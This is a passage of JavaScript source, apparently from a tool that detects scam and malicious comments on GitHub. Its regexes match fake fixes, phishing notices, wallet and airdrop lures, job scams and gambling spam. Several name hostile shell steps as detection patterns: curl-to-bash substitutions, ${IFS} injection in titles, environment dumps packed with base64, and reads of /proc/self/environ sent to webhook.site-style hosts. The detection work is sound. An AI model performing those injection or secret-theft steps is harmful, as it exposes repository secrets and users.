,3}(?:patched|fixed|fix|patch)\b/i;
const SAME_HERE = /\b(?:had|got|hit)\s{1,3}the\s{1,3}(?:exact\s{1,3})?same\b|\bsame\s{1,3}(?:issue|problem|bug|error|thing)\s{1,3}here\b/i;
const URGENT = /\b(?:unusual|suspicious|unauthori[sz]ed)\s{1,3}(?:login|sign-?in|access|activity)|\b(?:update|patch|act)\s{1,3}immediately\b|\bcritical\s{1,3}(?:security\s{1,3})?(?:vulnerability|update|alert|exploit)\b|\b(?:severe|serious)\s{1,3}(?:security\s{1,3})?(?:vulnerability|exploit)\b|\b(?:immediate|urgent)\s{1,3}(?:security\s{1,3})?(?:update|action|patch)\s{1,3}(?:is\s{1,3})?(?:required|needed|necessary)\b|\bsecurity\s{1,3}(?:alert|vulnerability\s{1,3}detected)\b|\baccount\s{1,3}(?:will\s{1,3}be|has\s{1,3}been)\s{1,3}(?:suspended|locked|deleted|restricted|compromised)\b|\bgithub\s{1,3}(?:security|support|scanner)\s{0,3}(?:team|notice)?\b/i;
const PATCHED = /\b(?:patched|fixed|repaired|hot-?fix(?:ed)?|cracked)\s{1,3}(?:[\w.-]{1,14}\s{1,3}){0,2}(?:builds?|version|release|binary|binaries|exe|dll|zip|archive|installer|package|client|copy|apk|jar)\b|\b(?:download|grab|get|install)\s{1,3}(?:[\w.-]{1,12}\s{1,3}){0,2}(?:patch(?:ed)?|fix(?:ed)?|hot-?fix)\b/i;
const PASSWORD = /(?:^|[^\p{L}\w-])(?:password|passcode|pass|pwd|pw)\s{0,3}(?:is\s|:|-\s|：)[\s*_`]{0,4}(?![!$<{(*[]|(['"])\1(?!\w))\S/imu;
const EVERY_PASSWORD = new RegExp(PASSWORD, 'gimu');
// "password for the zip is x" and "password → x". A "password=x" is mostly somebody's settings.
const PASSWORD_BARE = /(?:^|[\s(*_`])(?:password|passcode|pass|pwd|pw)(?:\s{1,3}(?:for|of|to)\s{1,3}(?:\w{1,12}\s{1,3}){0,2}(?:archive|zip|rar|7z|files?|folder|download|it)\s{0,3}(?:is\s|:)|\s{0,3}(?:→|[-=]>))\s{0,3}(?![=!$<{(*[]|(['"])\1(?!\w))\S/im;
const EVERY_BARE = new RegExp(PASSWORD_BARE, 'gim');
// "password: required" is an error message
const NO_PASSWORD = /(?:\bis|\bmust|[:：=]|(?<!\b(?:log|sign))-|\best|\bist|\bes|\bjest|\bé|\blà|是|は|는|은)\s{0,3}["'“«*_`]{0,3}\s{0,2}(?:(?:be|required|missing|invalid|incorrect|wrong|empty|blank|null|none|undefined|too|not|expired|changed|must|cannot|should|visible|hidden|shown|displayed|masked|saved|stored|sent|logged|printed|leaked|exposed|entered|typed|accepted|rejected|refused|checked|verified|encrypted|hashed|salted|reset|requested|needed|optional|correct|valid|hard-?coded|longer|shorter|in|sent|being|always|never|still|the|a|field|shows|visible|sichtbar|im)(?![\p{L}\d_])|visible|erforderlich|requis|obligator|obrigat|obbligator|wymagan|обязател|обов|bắt buộc|wajib|gerekli|zorunlu|必填|必须|必須|필수|مطلوب|आवश्यक|अनिवार्य)/giu;
// "PASS: Lint check." is a test result, when there are more lines like it
const TEST_LINE = /^[ \t]{0,8}(?:[-*]\s{1,3})?(?:PASS|FAIL)(?:ED)?:\s/gm;
const PASSED = /^([ \t]{0,8}(?:[-*]\s{1,3})?)PASS(?:ED)?:(?=\s{1,3}[A-Za-z-]{2,20}\s)|\bpass(?:ed)?:(?=\s{0,3}\d{1,6}\s{0,3}[|,;/]\s{0,3}fail)/gim;
// a password for a test account is no password for an archive
const LOGIN = /\b(?:log-?ins?|sign-?in|user(?:name)?|e-?mail|admin|(?:test|demo)\s{1,3}(?:account|user)|usuari[oa]|usuário|utilisateur|benutzer\p{L}{0,8}|utente|kullanıcı\p{L}{0,5}|giriş|użytkownik\p{L}{0,3}|akun)(?![\p{L}\d])|логин|логін|пользовател|користувач|用户|用戶|账[号户]|帳[號戶]|登[录錄入]|ユーザー|ログイン|アカウント|계정|사용자|로그인|아이디|المستخدم|यूज़र|यूजर|tài khoản/iu;
// "here is a disk image, authenticate with the password x"
// a sentence about the part of a program that lets people in, not about an account
const LOGIN_TALK = /\b(?:log|sign)[- ]?in\s{1,3}(?:form|page|screen|button|bug|issue|error|problem|flow)\b[^\n.!?,;:\u0001]{0,60}[.!?,;]\s/gi;
const LOGIN_TROUBLE = /\b(?:bugs?|issues?|errors?|problems?|(?:is|was|are|were)(?!\s{1,3}(?:(?:at|on|in|here|under|behind|below|above|live|online|public)\b|\/))|does|did|do|has|had|isn|wasn|doesn|didn|won|can|cannot|keeps?|stays?|never|still|not|no|broke\w{0,2}|fail\w{0,3}|crash\w{0,3}|freez\w{1,3}|hangs?|stopped|loops?)\b/i; // or it says where to log in
const LOGIN_WITH = /\b(?:authenticate|log\s?in|sign\s?in)\s{1,3}(?:with|using)\s{1,3}(?:the\s{1,3})?(?:password|passcode)\b/i;
const ARCHIVE = /\.(?:zip|rar|7z|exe|msi|iso|dmg|jar|apk)\b/i;
const FIX_ARCHIVE = /(?:^|[^a-z])(?:hot)?(?:fix|patch|update|repair|solution|solved|workaround)(?:e[ds]|er)?(?:[^a-z][^/]{0,80})?\.(?:zip|rar|7z|exe|msi|apk)$/i;
// logs, examples and fonts are not offered as a fix
const NO_FIX = /(?:^|[^a-z])(?:logs?|repro\w{0,10}|failed|before|after|manual|docs?|tests?|samples?|examples?|screenshots?|fonts?|diff|sources?|src)(?:[^a-z]|$)/i;
const DESK = '(?:(?:web|live|online|customer|official)\\s{1,3})?(?:support|help\\s?desk|customer\\s{1,3}(?:care|service)|live\\s{1,3}(?:chat|agents?))';
const SUPPORT = new RegExp(`\\b(?:contact|reach(?:\\s{1,3}out)?(?:\\s{1,3}to)?|message|(?:chat|talk|speak|connect)\\s{1,3}(?:to|with)|write\\s{1,3}to)\\s{1,3}(?:[\\w'’-]{1,12}\\s{1,3}){0,3}${DESK}\\b|\\b(?:via|through|visit|open|start)\\s{1,3}(?:(?:an?|the|our|their|this)\\s{1,3})?(?:(?:web|live|online|customer|official)\\s{1,3}(?:support|chat)|support\\s{1,3}(?:ticket|chat|desk|portal|page))\\b`, 'i');
const AGENT_CHAT = /\b(?:to\s{1,3}an?\s{1,3}agent\b|(?:initiate|start)\s{1,3}(?:an?\s{1,3})?(?:live\s{1,3})?(?:chat|conversation)\b|(?:live\s{1,3})?chat\s{1,3}(?:icon|button)\b|support\s{1,3}(?:line|agents?|team)\b)/i;
const LINK_TEXT = /\[([^\][\n]{1,80})\]\s?\(\s{0,3}<?https?:\/\/$/i;
const SUPPORT_NAME = /\[[^\][\n]{0,60}\b(?:support|help\s?(?:cent(?:er|re)|desk)|live\s?chat)(?:\s{1,3}(?:page|portal|request|team))?[\s*_]{0,3}\]\s?\(\s{0,3}<?https?:\/\/$/i;
const CAUTION = /\b(?:do\s?n[o']?t|never|nobody\s{1,3}should|(?:won|wouldn)['’]?t)\s{1,3}(?:\w{1,10}\s{1,3}){0,2}(?:run|execute|open|click|download|paste|install|trust)\b|(?<!\bnot\s)(?<!\bno\s)(?<!\bnot\sa\s)(?<!\banti[ -]?)\b(?:malware|malicious|virus(?:es)?|trojan|scam(?:mer)?s?|infostealer|stealer|phishing|obfuscated|spam|rat\s{1,3}malware)\b/i;
// The words above turn up in lures too ("don't open a new issue"). When a post also
// sells a command, the warning has to be about that command.
const BAD = '(?:malware|malicious|virus(?:es)?|trojan|scam(?:mer)?s?|infostealer|stealer|phishing|obfuscated|spam)';
const AIMED = new RegExp([
  '\\b(?:do\\s?n[o\']?t|never|nobody\\s{1,3}should|(?:i|we)\\s{1,3}(?:won|wouldn)[\'’]?t)\\s{1,3}(?:\\w{1,10}\\s{1,3}){0,2}(?:run|execute|open|click|download|paste|install|trust)\\s{1,3}(?:on\\s{1,3})?(?:(?:this|that|it|them|these|those|any\\s{1,3}of\\s{1,3}(?:this|these|it))\\b|(?:the\\s{1,3}|any\\s{1,3}|random\\s{1,3}|unknown\\s{1,3})(?:\\w{1,12}\\s{1,3}){0,2}(?:commands?|scripts?|links?|files?|code|archives?|zip|comments?)\\b)(?!\\s{1,3}(?:twice|again|as|with|without|unless|until|before|while|more|in|from|on|if)\\b)',
  `\\b(?:this|that|it|these|those|above|links?|commands?|scripts?|comments?|files?|accounts?|users?|contains?|careful|beware|warning|reported|nice|obvious|likely|probably|possibly)\\b[^\\n.!?]{0,80}\\b${BAD}\\b`,
  `^\\W{0,10}(?:\\w{1,12}\\s{1,3}){0,2}${BAD}\\W{0,10}$`,
].join('|'), 'im');
// "it is not a virus", "Defender calls it a trojan, that is a false positive"
const REASSURED = new RegExp(`\\bfalse\\s{1,3}(?:positive|alarm)|\\b(?:not|no|isn['’]?t|without|zero|free\\s{1,3}of)\\s{1,3}(?:\\w{1,10}\\s{1,3}){0,2}${BAD}\\b`, 'i');
const REASSURING = new RegExp(REASSURED, 'gi');
// "this command removes the malware" sells a command, it does not warn about it
const CLEANUP = new RegExp(`\\b(?:remov|clean|delet|stop|block|prevent|fix|kill|scan|eliminat)\\w{0,4}\\s{1,3}(?:\\w{1,12}\\s{1,3}){0,4}${BAD}\\b|\\b(?:log|console|error|warning)\\s{1,3}spam\\b`, 'gi');
// "is this legit?", "looks like an attack", "now my sessions are gone"
const DOUBT = /\b(?:is|are|was)\s{1,3}(?:this|that|it|these|the\s{1,3}(?:\w{1,12}\s{1,3}){1,2}?)\s{0,3}(?:(?:\w{1,12}|100\s?%)\s{1,3}){0,2}(?:legit\w{0,6}|safe|malware|malicious|scam|virus|trustworthy)\b[^.!\n]{0,60}\?|^\W{0,5}(?:legit|safe|scam|malware)\s?\?|\blooks?\s{1,3}like\s{1,3}(?:an?\s{1,3})?(?:attack|malware|scam|phishing)\b|\bi(?:['’]ve)?\s{1,3}(?:have\s{1,3})?reported\s{1,3}(?:this|that|these|those|the|both|all)\s{1,3}(?:users?|accounts?|comments?|repl(?:y|ies)|posts?|spam|scams?|malware)\b|\b(?:got|been|was|were)\s{1,3}(?:hacked|compromised|infected)\b|\bsessions?\s{1,3}(?:are|were|got)\s{1,3}(?:gone|stolen|hijacked)\b/im;
// "Is this safe? Sure" and "worked for me, is it legit?" are the seller talking
const SELF_SOLD = /\?\s{0,3}(?:yes|yep|yeah|sure|of\s{1,3}course|i\s{1,3}(?:think\s{1,3}so|checked|reviewed)|it\s{1,3}(?:is|was)|works?|for\s{1,3}me|no\s{1,3}problems?|sí|sim|oui|ja|tak|evet|да|はい|네|安全)(?![\p{L}])|\b(?:fixed|solved|sorted|worked|works|did\s{1,3}the\s{1,3}trick)\b[^.\n]{0,20}\bfor\s{1,3}me\b(?![^\n]{0,60}\b(?:but|until|then|now)\b)/iu;
// but "is this completely safe?" still asks
const ASSURED = /(?:\b(?:yes|yep|yeah|totally|perfectly|completely)\b|\b100\s?%)[^\n]{0,20}\b(?:safe|legit|clean|official)\b(?![^\n.!]{0,60}\?)|\b(?:it|this|that)(?:['’]s|\s{1,3}is)\s{1,3}(?:\w{1,10}\s{1,3})?(?:safe|legit|clean|official|real|not\s{1,3}(?:an?\s{1,3})?(?:scam|malware|virus|attack))\b(?![^\n]{0,60}\?)/i;
// replies sent by mail drag the whole thread along
const MAIL_REPLY = /(?<!-)-{2,}\s{0,3}(?:replied|original|forwarded)\s{1,3}message\s{0,3}-{2,}|\*{3}@\*{3}\.\*{3}|^On\s[^\n]{5,200}\bwrote:\s*$/im;

// English is above, the other languages are in languages.js
// "this never fixed it for me", "nobody has solved it" and "not sure this fixes it" claim nothing
const NO_FIX_CLAIM = new RegExp('(?:(?:\\b(?:not|cannot|no\\s{1,3}longer|never|nothing|nobody|no\\s{1,3}one|hardly|barely|partly|partially|sometimes|(?:none\\s{1,3}of|not\\s{1,3}even|nothing\\s{1,3}(?:in|on|from|of|here|above|below|about))(?:\\s{1,3}(?!(?:but|until|except|unless|then|so)\\b)\\w{1,15}){0,5}|no\\s{1,3}(?:version|solution|fix|answer|command|script|suggestion|workaround|update|comment|advice|tip|method|option|patch|amount)(?:\\s{1,3}(?!(?:but|until|except|unless|then|so|this|that|it)\\b)\\w{1,15}){0,5}|(?:none|neither|not\\s{1,3}(?:a\\s{1,3}single\\s{1,3})?one)(?:\\s{1,3}of\\s{1,3}(?:this|that|these|those|them|it))?|neither\\s{1,3}\\w{1,12}|neither(?:\\s{1,3}[\\w.-]{0,19}\\w){1,3}?\\s{1,3}nor(?:\\s{1,3}(?:this|that|it)\\b|(?:\\s{1,3}(?!(?:but|until|except|unless|then|so|this|that|it)\\b)[\\w.-]{0,19}\\w){1,3})|nothing\\s{1,3}(?:i|we)(?:[\'’]ve)?(?:\\s{1,3}\\w{1,12}){1,3})|n[\'’]t)'
  + '|\\b(?:not\\s{1,3}sure|unsure|unclear|wonder|doubt|can(?:not|[\'’]t)\\s{1,3}say|don[\'’]t\\s{1,3}(?:think|believe))\\s{1,3}(?:(?:if|that|whether)\\s{1,3})?(?:this|that|it))\\s{1,3}'
  + '(?:(?:have|has|had|been|be|really|actually|yet|fully|completely|even|ever|seem|appear|to)\\s{1,3}){0,3}(?:fix(?:ed|es)?|solve[ds]?|resolve[ds]?|cleared|sorted|work(?:s|ed)?)\\b', 'gi');
// a sentence ends at an empty line, and at a line break when the next line starts with a capital
const claimsInEnglish = (t) => FIX_CLAIM.test(t) && t.split(/\n[^\S\n]*(?:\n|(?=[A-Z]))/).some((part) => {
  const said = part.replace(NO_FIX_CLAIM, ' - ');
  return [...said.matchAll(new RegExp(FIX_CLAIM, 'gi'))].some((m) => !isAsked(said.slice(m.index + m[0].length, m.index + m[0].length + 80)));
});
/** Asks about the text as it was written, and about the one that the page shows. The last few stay in memory, since several rules ask the same. */
const remembered = (make) => {
  const pages = new Map();
  return (t) => {
    let page = pages.get(t);
    if (page === undefined) {
      if (pages.size > 7) pages.clear();
      pages.set(t, page = make(t));
    }
    return page;
  };
};
const onPage = remembered(asShown), seen = remembered(inSight);
const eitherWay = (ask) => (t) => ask(t) || (onPage(t) !== t && ask(onPage(t)));
/** For what makes rsGuard hold back: only the words that the page shows count. */
const asOnPage = (ask) => (t) => ask(onPage(t));
const claimsFix = eitherWay((t) => claimsInEnglish(t) || says('fix', t));
// "same error here" is how honest bug reports start as well
const sameHere = eitherWay((t) => SAME_HERE.test(t) || says('same', t));
const asksToRun = eitherWay((t) => RUN_REQUEST.test(t) || says('run', t));
const asksToPaste = eitherWay((t) => PASTE_RUN.test(t) || says('paste', t));
const sellsIt = (t) => claimsFix(t) || sameHere(t) || asksToRun(t) || asksToPaste(t) || PATCHED.test(t) || says('patched', t);
const sellsInEnglish = (t) => [FIX_CLAIM, SAME_HERE, RUN_REQUEST, PASTE_RUN, PATCHED].some((re) => re.test(t));
// "virus" is a word of other languages too, and "not a virus" is no warning in any of them
const warns = asOnPage((t) => CAUTION.test(t) || says('warn', t.replace(REASSURING, ' ')));
// a warning about the command itself, and not "this is not a virus". One foreign
// word below an English lure warns nobody.
const warnsOfThis = asOnPage((t) => !REASSURED.test(t) && !says('harmless', t) && (AIMED.test(t.replace(CLEANUP, ' ')) || (says('warn', t) && !sellsInEnglish(t))));
const doubts = asOnPage((t) => (DOUBT.test(t) && !ASSURED.test(t)) || (says('doubt', t) && !sellsInEnglish(t)));

// shell code in a title or a branch name is meant for a workflow that pastes it into a script
const TITLE_CODE = /\$\{IFS\}|\$\(\s{0,3}(?:env\s{0,3}[|)]|printenv|curl\s|wget\s|(?:ba)?sh\s{1,3}-c|cat\s{1,3}[~/$]|whoami|nc\s|python3?\s{1,3}-c|gh\s{1,3}auth|base64\s|\{\s{0,3}(?:curl|wget),)|["'`;]\s{0,3}(?:;|&&|\|\|?)\s{0,3}(?:(?:curl|wget)\s{1,3}(?:-|\$|[\"']?https?:|[\w-]{1,60}\.\w)|(?:ba)?sh\s{1,3}(?:-c|<)|python3?\s{1,3}(?:-c|<)|env\s{0,3}\||printenv\b|cat\s{1,3}\/|nc\s)|`\s{0,3}(?:curl|wget)\s[^`]{0,200}\|\s{0,3}(?:ba)?sh\s{0,3}`/i;
// a substitution that reads something, or a closing quote and at least two commands
const SUBSTITUTED = /\$\([^)\n]{0,200}\b(?:curl|wget|env|printenv|base64|whoami|git\s{1,3}config)\b/i;
const TITLE_BREAK = /["'`]\s{0,3}(?:;|&&|\|\|?)\s{0,3}\(?\s{0,3}(?:echo|env|git|cat|printenv|export|id|whoami|ps|python3?|node|(?:ba)?sh|eval|curl|wget|nc)\s[^\n]{0,300}(?:&&|\||\$\(|;)/i;
// the environment, packed so that the log does not mask it
const PACKED_ENV = /(?:^|[\s;&|(`])(?:env|printenv)\b[^\n`|]{0,200}\|\s{0,3}(?:gzip\b[^\n|]{0,40}\|\s{0,3})?(?:base64|xxd|openssl)\b|\benv;[^\n`]{0,200}\|\s{0,3}(?:gzip\b[^\n|]{0,40}\|\s{0,3})?(?:base64|xxd|openssl)\b/im;
// Nobody sees an HTML comment, but workflows and AI assistants get it with the rest of the text
const COMMENT_SECRET = /\/proc\/(?:self|\d+|\*)\/environ|\bprintenv\b|\bps\s{1,3}(?:aux\w{0,4}|-\w{0,3}e\w{0,3})\b|https?:\/\/(?:[\w-]{1,60}\.){0,4}(?:webhook\.site|requestbin\.\w+|interact\.sh|oast\.\w+|ntfy\.sh|pipedream\.net|trycloudflare\.com)\b/i;
const REF_CODE = /\$\(|\$\{IFS|[|;&`]\s{0,3}(?:(?:ba|z)?sh|curl|wget|env|echo)\b|`\s{0,3}(?:(?:ba|z)?sh|curl|wget|env|printenv|cat|id|whoami|echo)\b/i;
const BODY_CODE = /\$\{IFS\}[^\n]{0,200}(?:curl|wget|(?:ba)?sh)\b|\$\((?:curl|wget)\b[^\n]{0,300}(?:\$\(|`)\s{0,3}(?:env|printenv|cat|id|whoami)\b|["'][;)]{1,2}\s{0,3}(?:curl|wget)\s[^\n]{0,300}\$\{?(?:GITHUB_TOKEN|\w{0,30}_(?:TOKEN|SECRET|KEY))\b[^\n]{0,40}#|^\s{0,3}["'][;)]{0,2}\s{0,3}(?:;|&&|\|)\s{0,3}(?:curl|wget|env|printenv)\b|^\s{0,3}\/[a-z][\w-]{0,30}(?:[ \t][^\n"'`]{0,80})?["']\)?\s{0,3}(?:;|&&|\|\|?)\s{0,3}(?:echo|printf|curl|wget|env|printenv|eval|cat|id|whoami|(?:ba|z)?sh|python3?|node)\b/im;
// $(... | bash) outside a code block does nothing for a reader, only for a script that pastes the text in.
// The first part must not cross another $, or a long row of them gets slow.
const BODY_PIPE = /\$\(\s{0,3}(?:(?:echo|printf)\s[^\n|$]{1,100000}\|\s{0,3}(?:base64\s{1,3}(?:-d|-D|--decode)|xxd\s{1,3}-r)|(?:curl|wget)\s)[^\n|$]{0,300}\|\s{0,3}(?:sudo\s{1,3})?(?:ba|z)?sh\b[^\n)]{0,40}\)/i;

// "Your private key was leaked, move the funds now"
// What the links of a notice from GitHub are called. In a real one they lead to github.com.
const ACCOUNT_PAGE = /\bgithub\b.{0,40}\b(?:support|security|settings|password|2fa|two-factor|authenticat\w{1,6}|account|verif\w{1,8}|log-?in|sign-?in)\b|\b(?:change|reset|update)\s{1,3}(?:your\s{1,3})?password\b|\bsecurity\s{1,3}(?:log|settings)\b|\b(?:2fa|two-factor)\b|\bactive\s{1,3}sessions\b|\b(?:verify|secure|restore|unlock)\s{1,3}(?:your\s{1,3})?(?:\w{1,10}\s{1,3})?(?:account|identity|access)\b/i;
const FROM_GITHUB = /\byour\s{1,3}github\s{1,3}(?:account|password|profile)\b|\bgithub\s{1,3}(?:security|support|account)\b/i;
const REAL_GITHUB = ['github.com', 'github.blog', 'githubstatus.com', 'githubapp.com', 'githubcopilot.com']; // anybody can have a page on github.io
// surveys about GitHub, and its bug bounty
const NO_COPY = /^(?:hackerone\.com|forms\.gle|docs\.google\.com|forms\.office\.com|[\w-]{1,40}\.typeform\.com)$/;
const PICKED = /\b(?:you|your\s{1,3}(?:github\s{1,3})?(?:account|profile|wallet))\s{0,3}(?:have\s{1,3}been|has\s{1,3}been|were|was|are|is|'ve\s{1,3}been|'re)\s{1,3}(?:\w{1,12}\s{1,3}){0,2}(?:selected|chosen|eligible|qualified|allocated|awarded|rewarded)\b|\bcongratulations\b|\byou(?:'ve|\s{1,3}have)?\s{1,3}won\b(?!['’]t)|\b(?:selected|chosen|chose|picked)\s{1,3}(?:you|(?:\w{1,12}\s{1,3})?(?:developers|contributors))\b/i;
const PRIZE = /\b(?:airdrops?|giveaway)\b|\b(?:tokens?|coins?|(?:get|receive|claim)\s{1,3}(?:the\s{1,3})?\$?\w{2,14})\s{1,3}allocation\b|\b(?:free|worth\s{1,3}(?:of|in))\s{1,3}(?:\$?\w{1,12}\s{1,3})?(?:tokens?|coins?)\b|\$\s{0,2}\d[\d,.]{0,12}k?\s{1,3}(?:in|of|worth)\s{1,3}(?:\$?\w{1,12}\s{1,3}){0,2}(?:tokens?|coins?)\b|\$[A-Z]{3,8}\s{1,3}(?:tokens?|coins?|airdrop|rewards?)\b/i;
const GIVE_WALLET = /\bclaim\b[^\n]{0,60}\b(?:tokens?|airdrop|allocation|rewards?|bonus|share|coins?)\b|\b(?:connect|link|verify)\s{1,3}(?:(?:your|a|the)\s{1,3})?(?:\w{1,12}\s{1,3})?wallet\b/i;
// The same offer in the name of a project or a fund, sent to many people at once or to "GitHub contributors". Web3 projects write
// "connect your wallet" all day, so it takes one of those two.
const YOUR_WALLET = /\b(?:connect|link|verify|sync|add|register|attach|bind|validate)\s{1,3}your\s{1,3}(?:\w{1,12}\s{1,3})?wallet\b|\brefundable\s{1,3}deposit\b/gi;
const TO_GITHUB_PEOPLE = /\b(?:as\s{1,3}an?|registered|dear)\s{1,3}github\s{1,3}(?:contributor|member|developer|user)s?\b|\byour\s{1,3}github\s{1,3}account\s{1,3}(?:qualifies|is\s{1,3}eligible|was\s{1,3}selected)\b|\bgithub\s{1,3}(?:open-source\s{1,3})?(?:contributors|community)\b|\b(?:contribut\w{1,6}|active|activity|participating|work)\s{1,3}(?:on|in)\s{1,3}github\b/i;
const FUNDING = /\$\s{0,2}\d{1,3}(?:[.,]\d{3}){1,3}\s{1,3}(?:USD[CT]?|\$?[A-Z]{3,8})\b|\$\s{0,2}\d{1,4}\s?M\b|\b\d[\d.,]{2,12}\s{1,3}\$[A-Z]{3,8}\b|\b\d{1,4}\s?%\s{1,3}(?:APY|APR|rewards?)\b|\b(?:bonus|rewards?)\b[^.\n]{0,60}\b\d{1,4}\s?%|\b(?:airdrop|refundable\s{1,3}deposit)\b/i;
const WALLET = /\b0x[0-9a-f]{40}\b|\bbc1[0-9a-z]{25,60}\b/i;
const WALLET_KEY = /\b(?:(?:seed|recovery)\s{1,3}phrases?|mnemonics?|private[\s-]{1,3}keys?)\b/i;
const MOVE_FUNDS = /\b(?:move|transfer|send|migrate|withdraw)\s{1,3}(?:[\w']{1,12}\s{1,3}){0,4}(?:funds?|assets?|coins?|tokens?|balances?|them|crypto|money|wallets?)\b[^.\n]{0,60}\b(?:immediately|now|urgent\w{0,3}|asap|right\s{1,3}away|at\s{1,3}once|within|before|to\s{1,3}an?\s{1,3}(?:\w{1,10}\s{1,3})?(?:fresh|new|safe|secure))\b/i;

// "Hi @you, I saw your profile. A part-time role with side income, book a call." All four together,
// because job boards and honest questions have one or two of them.
const GREETING = /^[\s#*!]{0,5}(?:[^\n]{0,100}\n\s{0,5}){0,2}(?:(?:hi|hello|hey|dear)\b(?!\s{1,3}(?:all|everyone|everybody|folks|guys|team|contributors|community)\b)|@[a-z\d])/i;
const APPROACH = /\byour\s{1,3}(?:\w{1,12}\s{1,3})?(?:github|profile|work|repos\w{0,10}|projects?|skills|background|experience)\b|\b(?:look(?:ing)?\s{1,3}(?:for|to)|need|with)\s{1,3}(?:an?\s{1,3})?(?:\w{1,14}\s{1,3}){0,3}(?:collaborat\w{1,4}|partner|contributor|caller)\b/i;
const PITCH = /\b(?:side|extra|additional)\s{1,3}(?:\w{1,10}\s{1,3}(?:of\s{1,3})?)?income\b|\bpart-?\s?time[\s,]{1,3}(?:\w{1,10}[\s,]{1,3}){0,2}(?:opportunity|collaboration|role)\b|\bcollaboration\s{1,3}idea\b|\binterview\s{1,3}support\b|\b(?:client|attend|job)\s{1,3}interviews\b/i;
// somebody who asks for work
const APPLICANT = /\b(?:is|are)\s{1,3}there\s{1,3}(?:an?|any)\b[^.?\n]{0,80}\b(?:roles?|positions?|internships?|openings?|opportunit\w{1,3})\b[^.?\n]{0,60}\?|\bI(?:['’]m|\s{1,3}am)\s{1,3}(?:currently\s{1,3})?looking\s{1,3}for\s{1,3}(?:an?\s{1,3})?(?:[\w-]{1,14}\s{1,3}){0,3}(?:roles?|jobs?|positions?|internships?)\b|\blooking\s{1,3}for\s{1,3}(?:remote\s{1,3}|freelance\s{1,3}|paid\s{1,3}|some\s{1,3})?work\b/i;
// the same offer without a word about money: "I'm looking for a contributor to help with my business"
const HELPER = /\b(?:looking\s{1,3}for|seeking|need)\s{1,3}(?:an?\s{1,3})?(?:[\w-]{1,14}[\s,]{1,3}){0,4}(?:partner|contributor|collaborator)\b/i;
const MY_BUSINESS = /\b(?:help(?:ing)?|grow|for|with|in|assist)\s{1,3}(?:\w{1,10}\s{1,3}){0,2}my\s{1,3}(?:\w{1,10}\s{1,3})?business\b/i;
const PRIVATE_CONTACT = /\b(?:(?:calendly\.com|t\.me|wa\.me)\/|cal\.com\/[\w.-]{1,40}\/\w)|\b(?:telegram|what['’]?s\s?app)\b|[\w.+-]{1,64}@(?:gmail|googlemail|outlook|hotmail|proton|protonmail|yahoo)\.\w{2,3}\b/i;

// Betting, sex and "find anybody's address" sites, in the words that only their ads use. An honest post can have one of them, so it
// takes two from a new account and three from an old one.
const SHADY = new RegExp([
  'สล็อต\\s?(?:เว็บตรง|pg|แตก|ออนไลน์)|(?:บาคาร่า|คาสิโน|ไฮโล|แทงบอล|หวย)(?:ไทย)?ออนไลน์|เว็บพนัน|เว็บแทง',
  'nhà cái|nha cai(?=[^\\n]{0,80}\\buy tin\\b)|cổng game|game bài đổi thưởng|slot\\s?gacor|(?:situs|agen|bandar)\\s(?:judi|slot|togel)|judi online',
  '\\bslot\\s(?:online\\s)?(?:terpercaya|resmi|mudah\\s(?:menang|maxwin)|maxwin)|\\bmudah\\s(?:menang|maxwin)|\\b(?:daftar|link)\\s(?:situs\\s)?(?=slot\\b)',
  'deneme bonusu|canlı bahis|kaçak iddaa|bahis siteleri|онлайн[ -]казино|казино онлайн',
  '社工库|开盒网|娱乐城|博彩(?:平台|网站)|线上赌场|网赌被黑|网络赌博被黑|海角社区|(?:彩票|快三)[^\\s,。]{0,8}(?:导师|邀请码)|导师[^\\s,。]{0,4}带赚|大小单双|福[-·\\s]?利[-·\\s]?动[-·\\s]?漫|约炮',
  '먹튀\\s?검증|(?:토토|카지노|바카라)\\s?사이트|(?:no deposit|free spins) bonus|\\b(?:escort|call girls?) (?:service|agency|in)\\b',
].join('|'), 'giu');
// common words of such ads, only counted next to one of the above
const GAMBLING = /สล็อต|บาคาร่า|คาสิโน|เดิมพัน|cá (?:cược|độ)|game giải trí|đặt cược|\b(?:casinos?|slots?|jackpot|gacor|taruhan|togel|bahis)\b|казино|слот|ставк|фриспин|赌博|赌场|博彩|投注|娱乐平台|카지노|도박|베팅/giu;
// Chinese ads for lotteries and sex, whose own words also stand in honest posts: tea, sauna, a service at home. What gives them away is
// a contact written so that filters miss it: other characters for QQ and WeChat, odd brackets, or letters in place of digits.
const ZH_AD = /彩票|彩金|飞艇|长龙|必中|邀请码|赛车|上岸|单双|棋牌|快三|大发|导师|回血|带赚|计划群|上门|品茶|喝茶|茶友|新茶|按摩|桑拿|养生|会所|外围|兼职|保健|妹子|约会|莞式|夜场|全套|放水|\bspa\b/iu;
const ZH_HIDDEN = /[佱企][鵝鹅]\s?[a-z]?[^\p{L}\n]{1,8}\d{5,11}|荖溮|(?<![a-z])q\)?\s?\/\s?\d{6,11}|⎝\s?\d{5,11}|\d{5,11}\s?[嚸點点]\s?cc|[唯薇威葳]\s?[:：]\s?(?=[\dilo-]{9,16}(?![\w-]))(?=[\d-]{0,14}[ilo])[\dilo-]+/iu;
// words of people who fight such ads: filter lists, spam detectors, a hacked site
const TIDY = new RegExp([
  '\\b(?:block|deny|black|filter|allow)[\\s-]?lists?\\b|\\bblock(?:ed|ing|er)?\\b|\\bspam\\b|\\babuse\\b|\\bphishing\\b|\\bmalware\\b|\\bhacked\\b|\\bdatasets?\\b',
  '\\b(?:classif(?:y|ier|ication)|detect(?:s|ed|or|ion|ing)?|moderation)\\b|垃圾(?:评论|信息|广告)|屏蔽|黑名单|举报|拦截|数据集|洗钱|反诈',
  '\\b(?:deteksi|klasifikasi|(?:mem|di|pem)blokir(?:an)?|diretas|skripsi)\\b|phát hiện|bộ lọc|chặn|\\b(?:engelle|tespit|filtre|sınıfland)|차단|분류|탐지|필터|스팸|блокир|фильтр|классифи|спам|ตรวจจับ|บล็อก|สแปม',
  '\\b(?:terinfeksi|disusupi|peretas(?:an)?|(?:ter)?kena\\s{1,3}hack\\w{0,6})\\b|bị\\s(?:hack|tấn công)|nhiễm\\s(?:mã độc|virus|malware)|hackle(?:n|di)|взлом|(?:โดน|ถูก)แฮก|挂马|掛馬|해킹 ?당',
].join('|'), 'iu');

// "I lost my savings, a hacker got them back, write to him on WhatsApp". The FBI warns of these.
const COIN = /\b(?:bitcoins?|btc|crypto(?:s|currenc\w{1,3})?|usdt|eth(?:ereum)?|tether)\b/i;
const GET_BACK = /\b(?:recover(?:y|ing|ed|s)?|retriev(?:e|al|ing|ed)|reclaim(?:ing|ed|ers?)?|revers(?:e|ing|ed)|get(?:ting)?\s{1,3}back)\b/i;
